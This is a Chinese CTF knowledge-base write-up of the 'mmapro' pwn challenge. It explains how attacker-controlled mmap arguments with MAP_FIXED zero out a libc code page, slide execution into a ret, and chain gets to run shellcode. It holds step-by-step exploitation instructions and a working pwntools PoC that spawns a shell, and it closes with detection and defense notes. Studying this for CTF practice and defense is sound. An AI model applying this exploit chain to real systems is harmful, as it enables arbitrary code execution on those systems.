---
id: ctf-pwn-mmapro-controlled-mmap-zero-page-sled-stack-args-rop
title: mmapro：可控六参 mmap 以 MAP_FIXED|ANON|PRIVATE 覆零 libc 代码页，00 滑板落到 ret 后用栈上参数跳 gets 写 shellcode
type: scenario
domain: ctf
path: ctf/pwn
technique: controlled-mmap-fixed-anon-zero-page-sled-stack-args-rop
tags:
- ctf
- pwn
- mmap
- libc
- rop
- shellcode
- nop-sled
- amd64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1058
  verified_at: '2026-12-11T03:04:57+08:00'
  notes: 已对照原文与11张图核对：0x30失败/0x32成功覆零、mmap64页内add byte ptr[rax],al滑板、滑入fcvt_r相邻页、官方exp ptsname_r页(0x115000+0x57000)、RIP=0x32、ROPgadget 0x..ae032、gets写shellcode拿shell均一致；dedup top候选为其它mmap利用题，非同一链；无版本字段；无来源泄漏
url: /docs/ctf/pwn/ctf-pwn-mmapro-controlled-mmap-zero-page-sled-stack-args-rop/
draft: false
kb_aliases:
- mmapro
- mmapro
- mmap 覆写代码页
- 00 滑板
- add byte ptr [rax], al 滑板
- MAP_FIXED 匿名映射零页
- flags 0x32
- ROPgadget opcode c3 grep 032
---

## 一句话结论

题目泄露 `mmap` 地址（libc）并把六个 `mmap` 参数交给输入控制：用 `start=<libc 代码页基址>`、`prot=7`、`flags=MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED(0x32)` 把 libc 的一整页代码替换为零页；全 0 字节执行起来是 `add byte ptr [rax], al`（RAX=mmap 返回值=start，可写），形成跨零页的滑板，滑入相邻未改代码并命中 `ret`；此时栈上正是受控的六个 qword——把 flags 设为低字节为 0x32 的 `ret` gadget 地址（同时满足 mmap 标志语义），fd 设为 `gets`，offset 设为 start，即构成 ROP：`ret`→`gets(start)` 读入 shellcode→返回到 start 执行。

## 原理

- **题目形态**：`long a[6] = {mmap}; write(1, a, 8); read(0, a, sizeof(a)); mmap(a[0], ..., a[5]);`——泄露 libc 中 mmap 地址，并让攻击者完全控制 mmap 的 start/length/prot/flags/fd/offset 六个参数。
- **用 MAP_FIXED 覆盖代码页**：`MAP_FIXED(0x10)` 强制在指定地址建立映射，会替换该地址已有的 file-backed 映射。原文实测仅 `MAP_FIXED|MAP_ANONYMOUS(0x30)` 失败，补上 `MAP_PRIVATE(0x02)`（即 flags=0x32）后成功——对已有文件映射的区域做匿名覆盖，需要 private 语义。
- **零页滑板**：匿名映射按需分配零页，内容全为 `00`；执行时字节对 `00 00` 解码为 `add byte ptr [rax], al`。mmap 返回值 RAX=`start`（有效可写地址），该指令不改变控制流、RIP 前进 2 字节，于是执行流在零页上“滑行”，穿过整页后落入相邻未被覆盖的 libc 代码页。
- **落到 ret 与栈上参数**：相邻代码页中执行到某个 `ret` 时，栈顶就是 main 中那个受控数组的后半部分——`ret` 弹出 4 号参数（flags）作为返回地址。原文调试显示 RIP 变为 `0x32`（正好是 flags 值），即控制流被劫持到可控值上。
- **flags 的双重约束**：要同时满足（1）mmap 调用成功——低字节必须包含 `MAP_FIXED|MAP_ANONYMOUS|MAP_PRIVATE=0x32`（内核忽略未知高位标志）；（2）作为被弹出的返回地址必须可执行。解法是选一个 libc 中地址低字节为 `0x32` 的 `ret` 指令（如 `libc+0xae032`），用 `ROPgadget --binary libc.so.6 --opcode c3 | grep "032"` 枚举。
- **链条闭合**：返回地址=ret gadget → 再弹 5 号参数（fd）作为返回地址，设为 `gets`；此时 RDI 仍是 mmap 的 start 参数（`gets` 的参数），`gets(start)` 把攻击者输入写入零页（RWX 映射处）；gets 返回后弹 6 号参数（offset）=`start` → 返回到零页执行写入的 shellcode。
- **为什么可行**：程序把“任意地址映射”这一强原语直接暴露给输入，`MAP_FIXED` 可破坏已有代码映射，而调用约定把参数留在栈上与寄存器里，形成“参数即 ROP 槽”的错位利用。

## 触发条件

- 程序泄露 libc 地址，且允许攻击者完全控制 `mmap` 的六个参数（或等价的可控映射原语）。
- 目标页已存在的映射可被 `MAP_FIXED` 匿名私有映射覆盖；目标地址页对齐且位于有用代码页的下方（零页滑板需滑入未改代码）。
- 该 libc 中存在地址低字节为 0x32 的 ret gadget（可枚举），且 mmap 内核对未知高位标志不报错。
- 未启用 seccomp 限制 mmap/gets，或题目未限制输入字符。

## 利用步骤

1. 接收泄露的 mmap 地址，减 libc 符号偏移得到 libc 基址。
2. 选定要覆零的页：`start = libc.sym['mmap'] & ~0xfff`，把页起点的 libc 代码覆盖；需要滑入的相邻代码页选择目标函数开头（原文利用 `ptsname_r` 所在页）。
3. 计算 length：`offset = 目标代码页地址 - start`，使映射刚好覆盖零页并到达目标页起点。
4. 枚举 `ret` gadget：`ROPgadget --binary libc.so.6 --opcode c3 | grep "032"`，取一个地址作为 flags（低字节 0x32）。
5. 发送六个 qword：`start`、`offset`、`7`、`gadget`、`libc.sym['gets']`、`start`。
6. 程序调用 mmap 后执行零页滑板 → ret → gadget → gets(start)，发送 shellcode（如 `asm(shellcraft.sh())`），返回到 start 执行拿 shell。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
libc = ELF('./libc.so.6')
p = process('./mmapro')
libc.address = u64(p.recv(8)) - libc.sym['mmap']

start  = libc.sym['mmap'] & ~0xfff
target = libc.address + 0x16c000            # 含可用代码/ret 的页
length = target - start
gadget = libc.address + 0xae032             # 低字节 0x32 的 ret gadget

# mmap(start, length, PROT_RWX, MAP_FIXED|ANON|PRIVATE==0x32伪装的gadget, gets, start)
p.send(p64(start) + p64(length) + p64(7) + p64(gadget) +
       p64(libc.sym['gets']) + p64(start))
sleep(0.2)
p.sendline(asm(shellcraft.sh()))            # gets 写入零页，返回到 start 执行
p.interactive()
```

说明：原文在本地环境完整打通（零页滑板、RIP=0x32、gadget 选取、最终 shell），图片展示了 gdb 中 RIP 卡在 0x32 及拿到 shell 的过程。

## 变体与关联

- **滑板目标选择**：不同 libc 页的边界代码不同，可用 `pwntools+gdb` 观察滑板落点寄存器状态，爆破选择可用 gadget 的偏移（原文最后提到）。
- **同类的参数即 ROP 槽**：当程序直接按调用约定把用户可控参数传给 `mmap`/`mprotect` 等系统调用包装时，栈/寄存器残留参数可被 ret 链复用；参见 [[ctf-pwn-minishell-cleared-registers-rdi-residual-execve]]（残留寄存器利用思路）。
- **其它填零利用**：若目标函数指针落在被覆零页，`00 00` 也可作为“无操作”滑板使用；若可写 RWX，可直接 mprotect/mmap 后写 shellcode。
- **边界**：libc 未知、页不可覆盖（如 MAP_FIXED 被限制/页已被锁定）、找不到低字节 0x32 的 ret gadget、seccomp 禁 mmap 或 gets 时链失败。

## 检测与防御

- **CTF 出题侧**：不要把六个 mmap 参数全部交给输入；至少校验 `start` 不与已有映射/代码段重叠，或禁止 MAP_FIXED；用 seccomp 限制 mmap 只允许匿名低地址/只读。
- **真实程序**：用户可控的 mmap/mprotect 参数视为任意映射原语（可破坏代码页、JIT 注入）；强制 W^X、地址白名单、大小上限。
- **检测**：监控含 `MAP_FIXED` 的匿名可执行映射、覆盖已映射代码段的 mmap 调用；进程突然执行全零页（unbacked/零页执行）属于异常行为。
- **响应**：确认映射来源与参数，回滚进程；对暴露此类原语的接口做输入校验与权限最小化。
